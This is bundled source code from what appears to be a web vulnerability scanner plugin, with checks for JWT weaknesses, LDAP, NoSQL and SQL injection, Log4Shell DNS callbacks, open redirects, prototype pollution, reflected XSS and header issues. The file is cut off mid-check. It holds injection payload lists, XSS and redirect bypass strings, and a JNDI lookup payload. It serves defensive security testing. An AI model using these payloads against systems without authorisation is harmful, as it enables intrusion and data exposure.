var jwt_weak_signing_default = defineCheck(({ step }) => {
  step("analyzeTokens", (state, context) => {
    const { request, response } = context.target;
    const findings = [];
    const requestId = request.getId();
    const sources = [];
    const authHeader = request.getHeader("Authorization")?.[0];
    if (authHeader) sources.push(authHeader);
    const responseBody = response?.getBody()?.toText();
    if (responseBody) sources.push(responseBody);
    const setCookieHeaders = response?.getHeader("Set-Cookie") ?? [];
    for (const cookie of setCookieHeaders) {
      sources.push(cookie);
    }
    const tokens = /* @__PURE__ */ new Set();
    for (const source of sources) {
      const matches = source.match(JWT_REGEX2);
      if (matches) {
        for (const m of matches) tokens.add(m);
      }
    }
    const queryString = request.getQuery();
    const queryTokens = [];
    if (queryString) {
      const qMatches = queryString.match(JWT_REGEX2);
      if (qMatches) {
        for (const m of qMatches) {
          queryTokens.push(m);
          tokens.add(m);
        }
      }
    }
    for (const token of tokens) {
      const header = parseJwtHeader(token);
      if (!header) continue;
      if (header.alg === "none" || header.alg === "None" || header.alg === "NONE") {
        findings.push({
          name: "JWT Algorithm None",
          description: `A JWT token with \`alg: "none"\` was detected. This means the token has no signature verification, allowing anyone to forge tokens.

**Token header:**
\`\`\`json
${JSON.stringify(header, null, 2)}
\`\`\``,
          severity: Severity.CRITICAL,
          correlation: { requestID: requestId, locations: [] }
        });
        continue;
      }
      if (header.alg === "HS256" && header.typ === "JWT" && header.kid === void 0) {
        findings.push({
          name: "JWT Possibly Weak HMAC Signing",
          description: `A JWT signed with HS256 without a \`kid\` (Key ID) claim was detected. This may indicate a static shared secret that could be brute-forced.

**Token header:**
\`\`\`json
${JSON.stringify(header, null, 2)}
\`\`\``,
          severity: Severity.LOW,
          correlation: { requestID: requestId, locations: [] }
        });
      }
      if (queryTokens.includes(token)) {
        findings.push({
          name: "JWT Token in URL Query String",
          description: `A JWT token was found in the URL query string. Tokens in URLs are logged in browser history, server logs, and referrer headers, leading to token leakage.

**Token prefix:** \`${token.substring(0, 40)}...\``,
          severity: Severity.MEDIUM,
          correlation: { requestID: requestId, locations: [] }
        });
      }
      const payload = parseJwtPayload(token);
      if (payload?.exp !== void 0 && typeof payload.exp === "number") {
        const now = Math.floor(Date.now() / 1e3);
        if (payload.exp < now) {
          findings.push({
            name: "Expired JWT Token Still Served",
            description: `A JWT token with an expired \`exp\` claim (${new Date(payload.exp * 1e3).toISOString()}) is still being served by the application. This may indicate missing token expiry validation.

**Token prefix:** \`${token.substring(0, 40)}...\``,
            severity: Severity.LOW,
            correlation: { requestID: requestId, locations: [] }
          });
        }
      }
    }
    if (findings.length > 0) {
      return done({ findings, state });
    }
    return done({ state });
  });
  return {
    metadata: {
      id: "jwt-weak-signing",
      name: "JWT Vulnerability Detection",
      description: "Detects JWT tokens with algorithm none, weak HMAC signing, URL leakage, and expired tokens",
      type: "passive",
      tags: [Tags.JWT, Tags.CRYPTOGRAPHY],
      severities: [
        Severity.CRITICAL,
        Severity.MEDIUM,
        Severity.LOW
      ],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/ldap-injection/index.ts
var PAYLOADS4 = [
  "*",
  "*)(&",
  "*)(|",
  ")(cn=*",
  "*)%00",
  "*)(uid=*))"
];
var SIGNATURES = [
  "LDAP error",
  "javax.naming.",
  "LDAPException",
  "ldap_search",
  "No such object",
  "Invalid DN syntax",
  "ldap_bind",
  "Bad search filter"
];
var ldap_injection_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        testParams,
        currentPayloadIndex: 0,
        currentParamIndex: 0
      }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    if (state.currentPayloadIndex >= PAYLOADS4.length) {
      const nextParamIndex = state.currentParamIndex + 1;
      if (nextParamIndex >= state.testParams.length) {
        return done({ state });
      }
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: nextParamIndex,
          currentPayloadIndex: 0
        }
      });
    }
    const currentPayload = PAYLOADS4[state.currentPayloadIndex];
    if (currentPayload === void 0) {
      return done({ state });
    }
    const testValue = currentParam.value + currentPayload;
    const testRequestSpec = currentParam.inject(testValue);
    const { request: testRequest, response: testResponse } = await context.sdk.requests.send(testRequestSpec);
    if (testResponse !== void 0) {
      const responseBody = testResponse.getBody()?.toText();
      if (responseBody !== void 0) {
        for (const signature of SIGNATURES) {
          if (responseBody.includes(signature)) {
            return done({
              findings: [
                {
                  name: "LDAP Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to LDAP injection. The application returned an LDAP error message.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

**Error signature detected:**
\`\`\`
${signature}
\`\`\``,
                  severity: Severity.HIGH,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  return {
    metadata: {
      id: "ldap-injection",
      name: "LDAP Injection",
      description: "Detects LDAP injection vulnerabilities by injecting LDAP filter operators and detecting error signatures",
      type: "active",
      tags: [Tags.LDAP, Tags.INJECTION],
      severities: [Severity.HIGH],
      aggressivity: {
        minRequests: 1,
        maxRequests: PAYLOADS4.length
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentPayloadIndex: 0,
      currentParamIndex: 0
    }),
    when: (target) => {
      return hasParameters(target);
    }
  };
});

// packages/backend/src/checks/log4shell/index.ts
var LOG4J_PAYLOADS = [(host) => '${jndi:dns://' + host + '/a}'];
var INJECTABLE_HEADERS = [
  "User-Agent",
  "Referer",
  "X-Forwarded-For",
  "Accept",
  "X-Api-Version",
  "Authorization",
  "X-Request-Id",
  "Origin",
  "Accept-Language"
];
var ERROR_SIGNATURES3 = [
  "log4j",
  "Log4j",
  "jndi",
  "JndiLookup",
  "InitialContext",
  "JndiManager",
  "log4j2",
  "org.apache.logging.log4j",
  "JNDI",
  "NamingException",
  "javax.naming"
];
var log4shell_default = defineCheck(({ step }) => {
  step("probe", async (state, context) => {
    const settings = await jsfOobSettings(context.sdk);
    const targets = [
      ...extractParameters2(context).slice(0, 3).map((param) => ({ kind: "parameter", param })),
      ...["User-Agent", "X-Request-Id", "Referer"].map((headerName) => ({ kind: "header", headerName }))
    ];
    const probes = [];
    for (const target of targets) {
      const marker = "log4j-" + createPrefixedRandomId("").replace(/[^a-z0-9]/gi, "").toLowerCase().slice(0, 20);
      const callbackHost = marker + "." + settings.zone;
      const payload = LOG4J_PAYLOADS[0](callbackHost);
      const spec = target.kind === "parameter"
        ? target.param.inject(target.param.value + payload)
        : context.target.request.toSpec();
      if (target.kind === "header") spec.setHeader(target.headerName, payload);
      const started = Date.now();
      try {
        const result = await context.sdk.requests.send(spec);
        probes.push({ host: callbackHost, since: started, requestID: result.request.getId(), target: target.kind === "parameter" ? "parameter " + target.param.name : "header " + target.headerName });
      } catch {}
    }
    if (!probes.length) return done({ state });
    const { fetch: httpFetch } = await import("caido:http");
    const deadline = Date.now() + 30000;
    let matched;
    while (Date.now() < deadline && !matched) {
      const headers = { Accept: "application/json" };
      if (settings.apiKey) headers["Api-Key"] = settings.apiKey;
      const response = await httpFetch(settings.apiURL, { headers });
      if (response.status !== 200) throw new Error("Callback API returned HTTP " + response.status);
      const events = jsfOobEvents(await response.json());
      matched = probes.find((probe) => jsfHasCallback(events, probe.host, probe.since));
      if (!matched) await new Promise((resolve) => setTimeout(resolve, Math.min(5000, Math.max(0, deadline - Date.now()))));
    }
    if (!matched) return done({ state });
    return done({ state, findings: [{
      name: "Log4j DNS lookup observed in " + matched.target,
      description: "A unique DNS callback was observed after a JNDI lookup probe. This proves a DNS lookup reached the configured OOB zone; it does not prove remote code execution. Callback host: " + matched.host,
      severity: Severity.INFO,
      validationStatus: "suspected",
      correlation: { requestID: matched.requestID, locations: [] }
    }] });
  });
  return {
    metadata: {
      id: "log4shell",
      name: "Log4j DNS lookup (CVE-2021-44228 candidate)",
      description: "Sends bounded JNDI DNS probes to the configured OOB zone and reports a callback as an informational candidate",
      type: "active",
      tags: [Tags.LOG4J, Tags.INJECTION],
      severities: [Severity.INFO],
      aggressivity: { minRequests: 0, maxRequests: 6 }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({}),
    when: () => true
  };
});

// packages/backend/src/checks/nosql-injection/index.ts
var NOSQL_PAYLOADS = [
  "[$ne]=",
  "[$gt]=",
  "[$regex]=.*",
  '{"$gt":""}',
  '{"$ne":""}',
  "' || '1'=='1",
  "';return true;var a='"
];
var ERROR_SIGNATURES4 = [
  "MongoError",
  "MongoDB",
  "bson",
  "$err",
  "$where",
  "MongoServerError",
  "BSONTypeError"
];
var SIZE_CHANGE_THRESHOLD = 0.2;
var nosql_injection_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    const responseBody = context.target.response?.getBody()?.toText();
    const baselineLength = responseBody?.length ?? 0;
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        testParams,
        currentPayloadIndex: 0,
        currentParamIndex: 0,
        baselineLength
      }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    if (state.currentPayloadIndex >= NOSQL_PAYLOADS.length) {
      const nextParamIndex = state.currentParamIndex + 1;
      if (nextParamIndex >= state.testParams.length) {
        return done({ state });
      }
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: nextParamIndex,
          currentPayloadIndex: 0
        }
      });
    }
    const currentPayload = NOSQL_PAYLOADS[state.currentPayloadIndex];
    if (currentPayload === void 0) {
      return done({ state });
    }
    const testValue = currentParam.value + currentPayload;
    const testRequestSpec = currentParam.inject(testValue);
    const { request: testRequest, response: testResponse } = await context.sdk.requests.send(testRequestSpec);
    if (testResponse !== void 0) {
      const responseBody = testResponse.getBody()?.toText();
      if (responseBody !== void 0) {
        for (const signature of ERROR_SIGNATURES4) {
          if (responseBody.includes(signature)) {
            return done({
              findings: [
                {
                  name: "NoSQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to NoSQL injection. The application returned a MongoDB/NoSQL error message.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

**Error signature detected:**
\`\`\`
${signature}
\`\`\``,
                  severity: Severity.HIGH,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
        if (state.baselineLength > 0) {
          const sizeChange = Math.abs(responseBody.length - state.baselineLength) / state.baselineLength;
          if (sizeChange > SIZE_CHANGE_THRESHOLD) {
            return done({
              findings: [
                {
                  name: "Potential NoSQL Injection in parameter '" + currentParam.name + "'",
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} may be vulnerable to NoSQL injection. The response size changed significantly (${Math.round(sizeChange * 100)}%) when a NoSQL operator payload was injected.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

**Baseline size:** ${state.baselineLength} bytes
**Injected size:** ${responseBody.length} bytes`,
                  severity: Severity.HIGH,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  return {
    metadata: {
      id: "nosql-injection",
      name: "NoSQL Injection (MongoDB)",
      description: "Detects MongoDB NoSQL injection via operator injection and JavaScript injection payloads",
      type: "active",
      tags: [Tags.NOSQL, Tags.INJECTION],
      severities: [Severity.HIGH],
      aggressivity: {
        minRequests: 1,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentPayloadIndex: 0,
      currentParamIndex: 0,
      baselineLength: 0
    }),
    when: (target) => {
      return hasParameters(target);
    }
  };
});

// packages/backend/src/checks/open-redirect-advanced/index.ts
var REDIRECT_KEYWORDS = [
  "url",
  "redirect",
  "next",
  "return",
  "goto",
  "target",
  "destination",
  "forward",
  "rurl",
  "out",
  "view",
  "link",
  "ref",
  "returnto",
  "return_url",
  "redirect_uri",
  "continue",
  "callback"
];
var ATTACKER3 = "evil-scanner.invalid";
var PAYLOADS5 = [
  { payload: `https://${ATTACKER3}`, description: "Absolute HTTPS URL" },
  { payload: `http://${ATTACKER3}`, description: "Absolute HTTP URL" },
  { payload: `//${ATTACKER3}`, description: "Protocol-relative URL" },
  { payload: `\\/\\/${ATTACKER3}`, description: "Escaped slashes bypass" },
  { payload: `/\\${ATTACKER3}`, description: "Mixed slash/backslash" },
  { payload: `///${ATTACKER3}`, description: "Triple slash" },
  { payload: `////${ATTACKER3}`, description: "Quadruple slash" },
  { payload: `//${ATTACKER3}/%2f%2e%2e`, description: "Encoded dot-dot after host" },
  { payload: `//${ATTACKER3}@legitimate.com`, description: "Userinfo bypass @" },
  { payload: `https://${ATTACKER3}%60legitimate.com`, description: "Backtick bypass" },
  { payload: `https://${ATTACKER3}%0d%0a`, description: "CRLF in redirect" },
  { payload: `/%0d%0aLocation:%20http://${ATTACKER3}`, description: "Header injection redirect" },
  { payload: `javascript:alert(1)`, description: "JavaScript protocol handler" },
  { payload: `data:text/html,<script>alert(1)</script>`, description: "Data URI redirect" },
  { payload: `//google%E3%80%82com`, description: "Unicode fullwidth dot bypass" },
  { payload: `/${ATTACKER3}`, description: "Single slash + domain" },
  { payload: `https:${ATTACKER3}`, description: "Missing slashes in scheme" }
];
function isSuspiciousParam(name, value) {
  const lower = name.toLowerCase();
  const hasKeyword = REDIRECT_KEYWORDS.some((kw) => lower.includes(kw));
  const hasUrlInValue = value.startsWith("http://") || value.startsWith("https://") || value.startsWith("/");
  return hasKeyword || hasUrlInValue;
}
var open_redirect_advanced_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const allParams = extractParameters2(context);
    const testParams = allParams.filter(
      (p) => isSuspiciousParam(p.name, p.value)
    );
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testPayloads",
      state: { ...state, testParams, currentParamIndex: 0, currentPayloadIndex: 0 }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    let maxPayloads = PAYLOADS5.length;
    if (context.config.aggressivity === ScanAggressivity.LOW) {
      maxPayloads = 4;
    } else if (context.config.aggressivity === ScanAggressivity.MEDIUM) {
      maxPayloads = 9;
    }
    if (state.currentPayloadIndex >= maxPayloads) {
      const nextParamIndex = state.currentParamIndex + 1;
      if (nextParamIndex >= state.testParams.length) {
        return done({ state });
      }
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: nextParamIndex,
          currentPayloadIndex: 0
        }
      });
    }
    const payloadConfig = PAYLOADS5[state.currentPayloadIndex];
    if (payloadConfig === void 0) {
      return done({ state });
    }
    const requestSpec = currentParam.inject(payloadConfig.payload);
    const { request, response } = await context.sdk.requests.send(requestSpec);
    if (response !== void 0) {
      const statusCode = response.getCode();
      const locationHeader = response.getHeader("location")?.[0];
      let redirectTarget;
      if (statusCode >= 300 && statusCode < 400 && locationHeader) {
        redirectTarget = locationHeader;
      }
      if (redirectTarget === void 0) {
        const body = response.getBody()?.toText();
        if (body !== void 0) {
          const metaMatch = body.match(
            /content\s*=\s*["']\d+;\s*url\s*=\s*([^"']+)/i
          );
          if (metaMatch?.[1]) {
            redirectTarget = metaMatch[1];
          }
        }
      }
      if (redirectTarget !== void 0) {
        const hasAttacker = redirectTarget.includes(ATTACKER3) || redirectTarget.startsWith("javascript:") || redirectTarget.startsWith("data:");
        if (hasAttacker) {
          return done({
            findings: [
              {
                name: `Open Redirect in parameter '${currentParam.name}'`,
                description: `Parameter \`${currentParam.name}\` in ${currentParam.source} allows redirect to an attacker-controlled destination.

**Payload used:**
\`\`\`
${payloadConfig.payload}
\`\`\`

**Redirect target:** \`${redirectTarget}\`
**Technique:** ${payloadConfig.description}`,
                severity: Severity.MEDIUM,
                correlation: {
                  requestID: request.getId(),
                  locations: []
                }
              }
            ],
            state
          });
        }
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  return {
    metadata: {
      id: "open-redirect-advanced",
      name: "Advanced Open Redirect",
      description: "Detects open redirect with protocol-relative, escaped slash, unicode, CRLF, javascript:, and data: URI bypass techniques",
      type: "active",
      tags: [Tags.OPEN_REDIRECT, Tags.REDIRECT],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 1,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentParamIndex: 0,
      currentPayloadIndex: 0
    }),
    when: (target) => {
      const query = target.request.getQuery();
      return query !== void 0 && query !== "";
    }
  };
});

// packages/backend/src/checks/prototype-pollution/index.ts
var POLLUTION_PAYLOADS = [
  "__proto__[polluted]=true",
  "constructor[prototype][polluted]=true",
  "__proto__.polluted=true"
];
var STATUS_PAYLOAD = "__proto__[status]=510";
var prototype_pollution_default = defineCheck(({ step }) => {
  step("testPollution", async (state, context) => {
    if (state.currentPayloadIndex >= POLLUTION_PAYLOADS.length) {
      return continueWith({
        nextStep: "testStatusOverride",
        state
      });
    }
    const payload = POLLUTION_PAYLOADS[state.currentPayloadIndex];
    if (payload === void 0) {
      return done({ state });
    }
    const spec = context.target.request.toSpec();
    const currentQuery = context.target.request.getQuery();
    const separator = currentQuery ? "&" : "";
    spec.setQuery(currentQuery + separator + payload);
    const { request, response } = await context.sdk.requests.send(spec);
    if (response !== void 0) {
      const body = response.getBody()?.toText();
      if (body !== void 0 && (body.includes('"polluted":true') || body.includes('"polluted":"true"') || body.includes("'polluted':true"))) {
        return done({
          findings: [
            {
              name: "Prototype Pollution via Query Parameters",
              description: `The server is vulnerable to prototype pollution. Injecting \`${payload}\` into query parameters caused the polluted property to appear in the response.

**Payload used:**
\`\`\`
${payload}
\`\`\`

This can lead to property injection, denial of service, or in some cases remote code execution depending on how the polluted object is used.`,
              severity: Severity.HIGH,
              correlation: {
                requestID: request.getId(),
                locations: []
              }
            }
          ],
          state
        });
      }
    }
    return continueWith({
      nextStep: "testPollution",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  step("testStatusOverride", async (state, context) => {
    const spec = context.target.request.toSpec();
    const currentQuery = context.target.request.getQuery();
    const separator = currentQuery ? "&" : "";
    spec.setQuery(currentQuery + separator + STATUS_PAYLOAD);
    const { request, response } = await context.sdk.requests.send(spec);
    if (response !== void 0 && response.getCode() === 510) {
      return done({
        findings: [
          {
            name: "Prototype Pollution \u2014 Status Code Override",
            description: `The server is vulnerable to prototype pollution. Injecting \`${STATUS_PAYLOAD}\` caused the response status code to change to 510, indicating the server-side object prototype was polluted.

**Payload used:**
\`\`\`
${STATUS_PAYLOAD}
\`\`\`

This confirms server-side prototype pollution with control over HTTP response properties.`,
            severity: Severity.HIGH,
            correlation: {
              requestID: request.getId(),
              locations: []
            }
          }
        ],
        state
      });
    }
    return done({ state });
  });
  return {
    metadata: {
      id: "prototype-pollution",
      name: "Prototype Pollution",
      description: "Detects server-side JavaScript prototype pollution via query parameter injection",
      type: "active",
      tags: [Tags.PROTOTYPE_POLLUTION, Tags.INJECTION],
      severities: [Severity.HIGH],
      aggressivity: {
        minRequests: 1,
        maxRequests: POLLUTION_PAYLOADS.length + 1
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({
      currentPayloadIndex: 0
    })
  };
});

// packages/backend/src/checks/reflected-xss-advanced/index.ts
function isHtmlResponse(response) {
  const contentType = response.getHeader("Content-Type")?.[0]?.toLowerCase();
  return contentType === void 0 || contentType.includes("text/html");
}
var PAYLOADS6 = [
  // HTML context
  { payload: "<img src=x onerror=alert(1)>", context: "html", description: "Image tag with onerror" },
  { payload: "<svg/onload=alert(1)>", context: "html", description: "SVG tag with onload" },
  { payload: "<details open ontoggle=alert(1)>", context: "html", description: "Details tag with ontoggle" },
  { payload: '"><script>alert(1)</script>', context: "html", description: "Break attribute and inject script" },
  { payload: "<input onfocus=alert(1) autofocus>", context: "html", description: "Input tag with autofocus" },
  // Attribute context
  { payload: '" onfocus=alert(1) autofocus="', context: "attribute", description: "Double-quote attribute breakout" },
  { payload: "' onfocus=alert(1) autofocus='", context: "attribute", description: "Single-quote attribute breakout" },
  { payload: '" onmouseover="alert(1)', context: "attribute", description: "Event handler injection via double-quote" },
  // JavaScript context
  { payload: "'-alert(1)-'", context: "javascript", description: "Single-quote JS string breakout" },
  { payload: "';alert(1)//", context: "javascript", description: "Single-quote JS with statement injection" },
  { payload: "</script><script>alert(1)</script>", context: "javascript", description: "Script tag breakout" },
  // URL context
  { payload: "javascript:alert(1)", context: "url", description: "javascript: URI scheme" },
  // WAF bypass
  { payload: "<img src=x onerror=alert&#40;1&#41;>", context: "waf-bypass", description: "HTML entity encoded parentheses" },
  { payload: "<svg/onload=confirm(1)>", context: "waf-bypass", description: "SVG with confirm instead of alert" },
  { payload: "<img/src=x onerror=alert(1)>", context: "waf-bypass", description: "Slash instead of space" }
];
var reflected_xss_advanced_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testPayloads",
      state: { ...state, testParams, currentPayloadIndex: 0 }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.testParams.length === 0 || state.currentPayloadIndex >= PAYLOADS6.length) {
      return done({ state });
    }
    const payloadConfig = PAYLOADS6[state.currentPayloadIndex];
    if (payloadConfig === void 0) {
      return done({ state });
    }
    const originalBody = context.target.response?.getBody()?.toText();
    for (const param of state.testParams) {
      try {
        const requestSpec = param.inject(payloadConfig.payload);
        const { request, response } = await context.sdk.requests.send(requestSpec);
        if (response === void 0 || !isHtmlResponse(response)) continue;
        const responseBody = response.getBody()?.toText();
        if (responseBody === void 0) continue;
        const hasReflection = responseBody.includes(payloadConfig.payload);
        if (hasReflection) {
          const originalCount = originalBody !== void 0 ? originalBody.split(payloadConfig.payload).length - 1 : 0;
          const newCount = responseBody.split(payloadConfig.payload).length - 1;
          if (newCount > originalCount) {
            const repeat = await context.sdk.requests.send(param.inject(payloadConfig.payload));
            if (!repeat.response?.getBody()?.toText()?.includes(payloadConfig.payload)) continue;
            return done({
              findings: [
                {
                  name: `Potential reflected XSS (${payloadConfig.context}) in parameter '${param.name}'`,
                  description: `Parameter \`${param.name}\` in ${param.source} reflected the payload unencoded in two independent responses. This confirms reflection; browser execution and impact still require validation.

**Payload used:**
\`\`\`
${payloadConfig.payload}
\`\`\`

**Technique:** ${payloadConfig.description}`,
                  severity: Severity.HIGH,
                  correlation: {
                    requestID: request.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      } catch {
        continue;
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: { ...state, currentPayloadIndex: state.currentPayloadIndex + 1 }
    });
  });
  return {
    runOnDiscoveredTarget: true,
    metadata: {
      id: "reflected-xss-advanced",
      name: "Advanced Reflected Cross-Site Scripting",
      description: "Tests all request parameters for reproducible unencoded XSS payload reflection; browser execution remains unverified",
      type: "active",
      tags: [Tags.XSS],
      severities: [Severity.HIGH],
      aggressivity: {
        minRequests: 0,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().withQueryKeys().build(),
    initState: () => ({
      testParams: [],
      currentPayloadIndex: 0
    }),
    when: (target) => {
      const { request, response } = target;
      if (response === void 0) return false;
      if (!isHtmlResponse(response)) return false;
      const method = request.getMethod().toUpperCase();
      if (!["GET", "POST"].includes(method)) return false;
      const body = response.getBody()?.toText();
      return body !== void 0 && body.length > 0;
    }
  };
});

// packages/backend/src/checks/security-headers-missing/index.ts
var HEADER_CHECKS = [
  {
    header: "strict-transport-security",
    severity: Severity.LOW,
    name: "Missing Strict-Transport-Security (HSTS)",
    description: "The HTTPS HTML response lacks Strict-Transport-Security. This is a defense-in-depth gap; a downgrade attack has not been demonstrated."
  },
  {
    header: "x-content-type-options",
    severity: Severity.LOW,
    name: "Missing or Incorrect X-Content-Type-Options",
    description: "The HTML response lacks X-Content-Type-Options: nosniff. This is a hardening signal; it does not establish an exploitable MIME-sniffing path.",
    validate: (value) => value.toLowerCase().trim() === "nosniff"
  },
  {
    header: "referrer-policy",
    severity: Severity.INFO,
    name: "Missing Referrer-Policy",
    description: "The response does not include the `Referrer-Policy` header. Without a restrictive referrer policy, sensitive URL information (tokens, paths) may leak to third-party sites."
  },
  {
    header: "permissions-policy",
    severity: Severity.INFO,
    name: "Missing Permissions-Policy",
    description: "The response does not include the `Permissions-Policy` header. This header restricts which browser features (camera, microphone, geolocation) can be used by the page and embedded iframes."
  }
];
var security_headers_missing_default = defineCheck(({ step }) => {
  step("checkHeaders", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const contentType = response.getHeader("content-type")?.[0]?.toLowerCase();
    if (!contentType?.includes("text/html")) {
      return done({ state });
    }
    const findings = [];
    for (const check of HEADER_CHECKS) {
      if (check.header === "strict-transport-security" && !request.getUrl().startsWith("https://")) continue;
      const values = response.getHeader(check.header);
      const value = values?.[0];
      if (value === void 0) {
        findings.push({
          name: check.name,
          description: check.description,
          severity: check.severity,
          correlation: {
            requestID: request.getId(),
            locations: []
          }
        });
      } else if (check.validate && !check.validate(value)) {
        findings.push({
          name: check.name,
          description: check.description,
          severity: check.severity,
          correlation: {
            requestID: request.getId(),
            locations: []
          }
        });
      }
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "security-headers-missing",
      name: "Missing Security Headers",
      description: "Reports hardening gaps in HTML responses; HSTS is checked only over HTTPS and framing has a dedicated check",
      type: "passive",
      tags: [Tags.SECURITY_HEADERS],
      severities: [Severity.LOW, Severity.INFO],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/server-version-disclosure/index.ts
var VERSION_HEADERS = [
  "server",
  "x-powered-by",
  "x-aspnet-version",
  "x-aspnetmvc-version",
  "x-generator",
  "x-drupal-cache"
];
var VERSION_PATTERN = /\d+\.\d+/;
var server_version_disclosure_default = defineCheck(({ step }) => {
  step("checkHeaders", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const findings = [];
    for (const headerName of VERSION_HEADERS) {
      const values = response.getHeader(headerName);
      const value = values?.[0];
      if (value !== void 0 && VERSION_PATTERN.test(value)) {
        findings.push({
          name: `Server Version Disclosed in '${headerName}'`,
          description: `The response header \`${headerName}\` discloses version information: \`${value}\`. Exposing server software versions aids attackers in identifying known vulnerabilities for the specific version.

**Header:** \`${headerName}: ${value}\``,
          severity: Severity.INFO,
          correlation: {
            requestID: request.getId(),
            locations: []
          }
        });
      }
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "server-version-disclosure",
      name: "Server Version Disclosure",
      description: "Detects server software version information leaked through response headers",
      type: "passive",
      tags: [Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.INFO],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/sqli-mssql-error/index.ts
var PAYLOADS7 = ["'", '"', "; WAITFOR DELAY '0:0:0'--"];
var SIGNATURES2 = [
  "Unclosed quotation mark",
  "Microsoft OLE DB Provider for SQL Server",
  "Incorrect syntax near",
  "ODBC SQL Server Driver",
  "SQLServer JDBC Driver",
  "com.microsoft.sqlserver.jdbc"
];
var SIGNATURE_PATTERNS = [
  /Procedure or function.*expects parameter/
];
var sqli_mssql_error_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        testParams,
        currentPayloadIndex: 0,
        currentParamIndex: 0
      }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    if (state.currentPayloadIndex >= PAYLOADS7.length) {
      const nextParamIndex = state.currentParamIndex + 1;
      if (nextParamIndex >= state.testParams.length) {
        return done({ state });
      }
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: nextParamIndex,
          currentPayloadIndex: 0
        }
      });
    }
